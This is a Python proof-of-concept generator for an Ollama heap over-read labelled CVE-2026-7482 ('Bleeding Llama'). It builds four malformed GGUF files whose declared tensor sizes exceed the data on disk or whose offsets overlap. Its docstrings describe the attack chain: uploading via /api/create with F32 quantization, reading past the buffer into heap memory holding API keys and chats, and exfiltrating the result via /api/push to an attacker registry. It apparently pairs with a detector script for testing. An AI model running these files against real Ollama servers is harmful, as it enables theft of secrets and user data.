#!/usr/bin/env python3
"""
GGUF POC Generator for CVE-2026-7482 (Bleeding Llama)

Creates a minimal GGUF v3 file where a tensor's declared shape × type_size
exceeds the actual on-disk tensor data — the exact condition that triggers
the heap OOB read in Ollama's quantization path.

Exploitation flow (Ollama < 0.17.1):
  1. POST /api/create  with quantize: F32, from: <this .gguf>
  2. WriteTo → ConvertToF32(src, F16, Elements()) iterates Elements() times
     reading 2 bytes per element from a Go buffer sized to the *real* file data
  3. Elements() = product(shape) is attacker-controlled → reads past buffer
  4. POST /api/push to attacker registry serializes leaked heap bytes

This POC creates the trigger condition; actual exploitation requires an
Ollama instance running with OLLAMA_HOST=0.0.0.0 and version < 0.17.1.
"""

import struct
import sys
import os
from pathlib import Path

# ── GGUF constants ──────────────────────────────────────────────────────────
GGUF_MAGIC   = 0x46554747  # "GGUF" in little-endian
GGUF_VERSION = 3
GGUF_DEFAULT_ALIGNMENT = 32

# GGUFValueType enum
GGUF_TYPE_UINT8   = 0
GGUF_TYPE_INT8    = 1
GGUF_TYPE_UINT16  = 2
GGUF_TYPE_INT16   = 3
GGUF_TYPE_UINT32  = 4
GGUF_TYPE_INT32   = 5
GGUF_TYPE_FLOAT32 = 6
GGUF_TYPE_BOOL    = 7
GGUF_TYPE_STRING  = 8
GGUF_TYPE_ARRAY   = 9
GGUF_TYPE_UINT64  = 10
GGUF_TYPE_INT64   = 11
GGUF_TYPE_FLOAT64 = 12

# GGMLQuantizationType enum (subset relevant to CVE)
GGML_TYPE_F32 = 0   # 4 bytes/elem
GGML_TYPE_F16 = 1   # 2 bytes/elem
GGML_TYPE_Q4_0 = 2
GGML_TYPE_Q8_0 = 8
GGML_TYPE_I8   = 24
GGML_TYPE_I16  = 25
GGML_TYPE_I32  = 26
GGML_TYPE_BF16 = 30

# bytes_per_element for simple types
SIMPLE_TYPE_SIZES = {
    GGML_TYPE_F32: 4,
    GGML_TYPE_F16: 2,
    GGML_TYPE_I8:  1,
    GGML_TYPE_I16: 2,
    GGML_TYPE_I32: 4,
    GGML_TYPE_BF16: 2,
}

# Quantized block types: (block_size, bytes_per_block)
BLOCK_TYPE_SIZES = {
    GGML_TYPE_Q4_0: (32, 18),
    3:  (32, 20),   # Q4_1
    6:  (32, 22),   # Q5_0
    7:  (32, 24),   # Q5_1
    GGML_TYPE_Q8_0: (32, 34),
    9:  (32, 40),   # Q8_1
    10: (256, 84),  # Q2_K
    11: (256, 110), # Q3_K
    12: (256, 144), # Q4_K
    13: (256, 176), # Q5_K
    14: (256, 210), # Q6_K
}


def ggml_nbytes(n_elements: int, qtype: int) -> int:
    """Compute byte size for n_elements of the given quantization type."""
    if qtype in SIMPLE_TYPE_SIZES:
        return n_elements * SIMPLE_TYPE_SIZES[qtype]
    if qtype in BLOCK_TYPE_SIZES:
        block_size, bytes_per_block = BLOCK_TYPE_SIZES[qtype]
        if n_elements % block_size != 0:
            raise ValueError(
                f"n_elements={n_elements} not divisible by block_size={block_size} "
                f"for qtype={qtype}"
            )
        return (n_elements // block_size) * bytes_per_block
    raise ValueError(f"Unsupported qtype={qtype}")


def ggml_pad(x: int, n: int) -> int:
    """Pad x up to the next multiple of n."""
    return ((x + n - 1) // n) * n


# ── Binary helpers ──────────────────────────────────────────────────────────

def write_string(buf: bytearray, s: str):
    """Append a GGUF string (uint64 length + UTF-8 bytes) to buf."""
    encoded = s.encode("utf-8")
    buf += struct.pack("<Q", len(encoded))
    buf += encoded


def write_metadata_kv(buf: bytearray, key: str, vtype: int, value):
    """Append a metadata KV pair to buf."""
    write_string(buf, key)
    buf += struct.pack("<I", vtype)
    if vtype == GGUF_TYPE_STRING:
        write_string(buf, value)
    elif vtype == GGUF_TYPE_UINT32:
        buf += struct.pack("<I", value)
    elif vtype == GGUF_TYPE_UINT64:
        buf += struct.pack("<Q", value)
    elif vtype == GGUF_TYPE_INT32:
        buf += struct.pack("<i", value)
    elif vtype == GGUF_TYPE_FLOAT32:
        buf += struct.pack("<f", value)
    elif vtype == GGUF_TYPE_BOOL:
        buf += struct.pack("<B", 1 if value else 0)
    elif vtype == GGUF_TYPE_ARRAY:
        elem_type, elems = value
        buf += struct.pack("<I", elem_type)
        buf += struct.pack("<Q", len(elems))
        for elem in elems:
            if elem_type == GGUF_TYPE_STRING:
                write_string(buf, elem)
            elif elem_type == GGUF_TYPE_UINT32:
                buf += struct.pack("<I", elem)
            elif elem_type == GGUF_TYPE_INT32:
                buf += struct.pack("<i", elem)
            elif elem_type == GGUF_TYPE_FLOAT32:
                buf += struct.pack("<f", elem)
            else:
                raise ValueError(f"Unsupported array elem_type={elem_type}")
    else:
        raise ValueError(f"Unsupported metadata vtype={vtype}")


def write_tensor_info(buf: bytearray, name: str, dims: list[int], qtype: int, offset: int):
    """Append a tensor info entry to buf. dims stored in GGUF order (reversed)."""
    write_string(buf, name)
    buf += struct.pack("<I", len(dims))
    for d in reversed(dims):  # GGUF stores innermost-first
        buf += struct.pack("<Q", d)
    buf += struct.pack("<I", qtype)
    buf += struct.pack("<Q", offset)


# ── POC variants ────────────────────────────────────────────────────────────

def generate_poc_basic(output_path: str):
    """
    POC Variant 1: Basic shape/data mismatch.

    Declares one F16 tensor with shape [512] (512 × 2 = 1024 bytes needed)
    but only writes 128 bytes of actual data. The 896-byte shortfall is the
    OOB read window that would leak heap memory in Ollama < 0.17.1.
    """
    tensor_name = "token_embd.weight"
    dims = [512]
    qtype = GGML_TYPE_F16  # source type = F16 (2 bytes/elem)
    declared_nbytes = ggml_nbytes(512, qtype)  # 1024
    actual_data_bytes = 128  # ← only this much real data; rest is the "OOB window"
    alignment = GGUF_DEFAULT_ALIGNMENT

    # ── Build header + metadata + tensor_info ───────────────────────────
    buf = bytearray()

    # Header (will be prepended after we compute sizes)
    # Metadata: minimal set for Ollama to accept the file
    metadata = bytearray()
    write_metadata_kv(metadata, "general.architecture", GGUF_TYPE_STRING, "llama")
    write_metadata_kv(metadata, "general.name",         GGUF_TYPE_STRING, "cve-2026-7482-poc")
    write_metadata_kv(metadata, "general.alignment",    GGUF_TYPE_UINT32, alignment)

    # Tensor info
    ti = bytearray()
    # offset = 0 relative to data_offset
    write_tensor_info(ti, tensor_name, dims, qtype, 0)

    # Compute data_offset
    header_size = 4 + 4 + 8 + 8  # 24 bytes
    data_offset = ggml_pad(header_size + len(metadata) + len(ti), alignment)

    # ── Assemble file ───────────────────────────────────────────────────
    # Header
    buf += struct.pack("<I", GGUF_MAGIC)
    buf += struct.pack("<I", GGUF_VERSION)
    buf += struct.pack("<Q", 1)  # tensor_count
    buf += struct.pack("<Q", 3)  # metadata_kv_count

    # Metadata
    buf += metadata

    # Tensor info
    buf += ti

    # Padding to data_offset
    pad_len = data_offset - len(buf)
    buf += b"\x00" * pad_len

    # Tensor data (only actual_data_bytes, NOT the full declared_nbytes)
    # This is the root cause: file ends short of declared tensor extent
    buf += b"\xAA" * actual_data_bytes

    # NO further padding — the file is deliberately short

    with open(output_path, "wb") as f:
        f.write(buf)

    print(f"[+] POC variant 1 written to: {output_path}")
    print(f"    Tensor: {tensor_name}")
    print(f"    Declared shape: {dims} × F16 = {declared_nbytes} bytes")
    print(f"    Actual data on disk: {actual_data_bytes} bytes")
    print(f"    OOB read window: {declared_nbytes - actual_data_bytes} bytes")
    print(f"    File size: {len(buf)} bytes")
    print(f"    data_offset: {data_offset}")


def generate_poc_quantize_trigger(output_path: str):
    """
    POC Variant 2: Mimics the exact Bleeding Llama attack vector.

    Declares a tensor as F16 with shape large enough to create a significant
    heap OOB read when Ollama's /api/create quantize=F32 path calls
    ConvertToF32(src, F16, Elements()).

    The attack chain:
      1. Attacker uploads this GGUF via /api/create with quantize: F32
      2. ConvertToF32 reads product(shape) * 2 bytes (F16) from source buffer
      3. Source buffer is only as large as the real file data
      4. The read goes OOB into process heap (env vars, API keys, chats)
      5. Output F32 tensor (4 bytes/elem) contains leaked data
      6. /api/push sends the poisoned model to attacker's registry

    Shape [4096] × F16 = 8192 bytes declared, but only 256 bytes on disk.
    OOB window = 7936 bytes → enough to leak secrets.
    """
    tensor_name = "blk.0.attn_q.weight"
    dims = [4096]
    qtype = GGML_TYPE_F16
    declared_nbytes = ggml_nbytes(4096, qtype)  # 8192
    actual_data_bytes = 256
    alignment = GGUF_DEFAULT_ALIGNMENT

    metadata = bytearray()
    write_metadata_kv(metadata, "general.architecture", GGUF_TYPE_STRING, "llama")
    write_metadata_kv(metadata, "general.name",         GGUF_TYPE_STRING, "bleeding-llama-poc")
    write_metadata_kv(metadata, "general.alignment",    GGUF_TYPE_UINT32, alignment)
    # Minimal llama metadata to make Ollama accept the model
    write_metadata_kv(metadata, "llama.context_length",  GGUF_TYPE_UINT32, 2048)
    write_metadata_kv(metadata, "llama.embedding_length", GGUF_TYPE_UINT32, 4096)

    ti = bytearray()
    write_tensor_info(ti, tensor_name, dims, qtype, 0)

    header_size = 24
    data_offset = ggml_pad(header_size + len(metadata) + len(ti), alignment)

    buf = bytearray()
    buf += struct.pack("<I", GGUF_MAGIC)
    buf += struct.pack("<I", GGUF_VERSION)
    buf += struct.pack("<Q", 1)  # tensor_count
    buf += struct.pack("<Q", 5)  # metadata_kv_count

    buf += metadata
    buf += ti
    pad_len = data_offset - len(buf)
    buf += b"\x00" * pad_len

    # Deliberately short: only 256 bytes instead of 8192
    buf += b"\xBB" * actual_data_bytes

    with open(output_path, "wb") as f:
        f.write(buf)

    print(f"[+] POC variant 2 written to: {output_path}")
    print(f"    Tensor: {tensor_name}")
    print(f"    Declared shape: {dims} × F16 = {declared_nbytes} bytes")
    print(f"    Actual data on disk: {actual_data_bytes} bytes")
    print(f"    OOB read window: {declared_nbytes - actual_data_bytes} bytes")
    print(f"    Attack vector: /api/create quantize=F32 → ConvertToF32 OOB → /api/push exfil")


def generate_poc_multi_tensor(output_path: str):
    """
    POC Variant 3: Multi-tensor with one malicious tensor hidden among
    legitimate-looking ones. Tests that detection tools catch the needle.

    Tensor 0: legitimate (shape [64] × F32 = 256 bytes, fully backed)
    Tensor 1: malicious  (shape [8192] × F16 = 16384 declared, 512 actual)
    Tensor 2: legitimate (shape [128] × F32 = 512 bytes, fully backed)
    """
    alignment = GGUF_DEFAULT_ALIGNMENT

    tensors = [
        # (name, dims, qtype, is_malicious)
        ("output.weight",        [64],   GGML_TYPE_F32, False),
        ("blk.0.ffn_up.weight",  [8192], GGML_TYPE_F16, True),
        ("blk.0.ffn_down.weight",[128],  GGML_TYPE_F32, False),
    ]

    metadata = bytearray()
    write_metadata_kv(metadata, "general.architecture", GGUF_TYPE_STRING, "llama")
    write_metadata_kv(metadata, "general.name",         GGUF_TYPE_STRING, "multi-tensor-poc")
    write_metadata_kv(metadata, "general.alignment",    GGUF_TYPE_UINT32, alignment)

    # Compute tensor offsets and data
    ti = bytearray()
    current_offset = 0
    tensor_data_parts = []

    for name, dims, qtype, malicious in tensors:
        n_elements = 1
        for d in dims:
            n_elements *= d
        declared_nbytes = ggml_nbytes(n_elements, qtype)

        write_tensor_info(ti, name, dims, qtype, current_offset)

        if malicious:
            # Write only a fraction of declared bytes
            actual = 512
            tensor_data_parts.append(b"\xCC" * actual)
        else:
            actual = declared_nbytes
            tensor_data_parts.append(b"\x00" * actual)

        current_offset = ggml_pad(current_offset + actual, alignment)

    header_size = 24
    data_offset = ggml_pad(header_size + len(metadata) + len(ti), alignment)

    buf = bytearray()
    buf += struct.pack("<I", GGUF_MAGIC)
    buf += struct.pack("<I", GGUF_VERSION)
    buf += struct.pack("<Q", len(tensors))
    buf += struct.pack("<Q", 3)  # metadata_kv_count

    buf += metadata
    buf += ti
    pad_len = data_offset - len(buf)
    buf += b"\x00" * pad_len

    for part in tensor_data_parts:
        buf += part
        # Pad each tensor to alignment
        pad = ggml_pad(len(part), alignment) - len(part)
        buf += b"\x00" * pad

    with open(output_path, "wb") as f:
        f.write(buf)

    print(f"[+] POC variant 3 written to: {output_path}")
    print(f"    3 tensors (1 malicious hidden among 2 legitimate)")
    for name, dims, qtype, malicious in tensors:
        n_elements = 1
        for d in dims:
            n_elements *= d
        declared = ggml_nbytes(n_elements, qtype)
        status = "MALICIOUS" if malicious else "OK"
        print(f"    [{status}] {name}: shape={dims} type=F{qtype} declared={declared}B")


def generate_poc_offset_overlap(output_path: str):
    """
    POC Variant 4: Offset overlap — two tensors whose declared ranges overlap.
    This is a structural variant where the second tensor's offset falls inside
    the first tensor's declared range, creating a different kind of OOB pattern.

    Also tests the gguf.cpp sequential-offset check (line 747):
      ti.offset != ctx->size  →  non-monotonic offsets rejected by ggml C++ loader
    """
    alignment = GGUF_DEFAULT_ALIGNMENT

    # Tensor 0: F32, shape [256], declared 1024 bytes at offset 0
    # Tensor 1: F16, shape [4096], declared 8192 bytes at offset 512 (OVERLAP!)
    tensors = [
        ("tensor_a", [256],  GGML_TYPE_F32, 0),
        ("tensor_b", [4096], GGML_TYPE_F16, 512),  # overlaps into tensor_a
    ]

    metadata = bytearray()
    write_metadata_kv(metadata, "general.architecture", GGUF_TYPE_STRING, "llama")
    write_metadata_kv(metadata, "general.name",         GGUF_TYPE_STRING, "offset-overlap-poc")
    write_metadata_kv(metadata, "general.alignment",    GGUF_TYPE_UINT32, alignment)

    ti = bytearray()
    for name, dims, qtype, offset in tensors:
        write_tensor_info(ti, name, dims, qtype, offset)

    header_size = 24
    data_offset = ggml_pad(header_size + len(metadata) + len(ti), alignment)

    buf = bytearray()
    buf += struct.pack("<I", GGUF_MAGIC)
    buf += struct.pack("<I", GGUF_VERSION)
    buf += struct.pack("<Q", len(tensors))
    buf += struct.pack("<Q", 3)  # metadata_kv_count

    buf += metadata
    buf += ti
    pad_len = data_offset - len(buf)
    buf += b"\x00" * pad_len

    # Write data that covers the union of all declared ranges
    # max_end = max(offset + declared_nbytes for each tensor)
    max_end = max(
        offset + ggml_nbytes(1 * dims[0], qtype)
        for name, dims, qtype, offset in tensors
    )
    buf += b"\xDD" * min(max_end, 2048)  # cap at 2048 for POC size

    with open(output_path, "wb") as f:
        f.write(buf)

    print(f"[+] POC variant 4 written to: {output_path}")
    print(f"    Tensor A: offset=0, shape=[256] F32, declared=1024B")
    print(f"    Tensor B: offset=512, shape=[4096] F16, declared=8192B (OVERLAP at byte 512)")
    print(f"    ggml C++ loader rejects this (ti.offset != ctx->size check)")
    print(f"    Ollama Go loader may accept this (no monotonic offset check)")


# ── Main ────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    out_dir = Path(__file__).parent

    print("=" * 70)
    print("CVE-2026-7482 (Bleeding Llama) — GGUF POC Generator")
    print("=" * 70)
    print()

    generate_poc_basic(str(out_dir / "poc_basic_shape_mismatch.gguf"))
    print()

    generate_poc_quantize_trigger(str(out_dir / "poc_bleeding_llama.gguf"))
    print()

    generate_poc_multi_tensor(str(out_dir / "poc_multi_tensor.gguf"))
    print()

    generate_poc_offset_overlap(str(out_dir / "poc_offset_overlap.gguf"))
    print()

    print("=" * 70)
    print("All POC files generated successfully.")
    print("Run gguf_cve2026_7482_detector.py to audit them.")
    print("=" * 70)
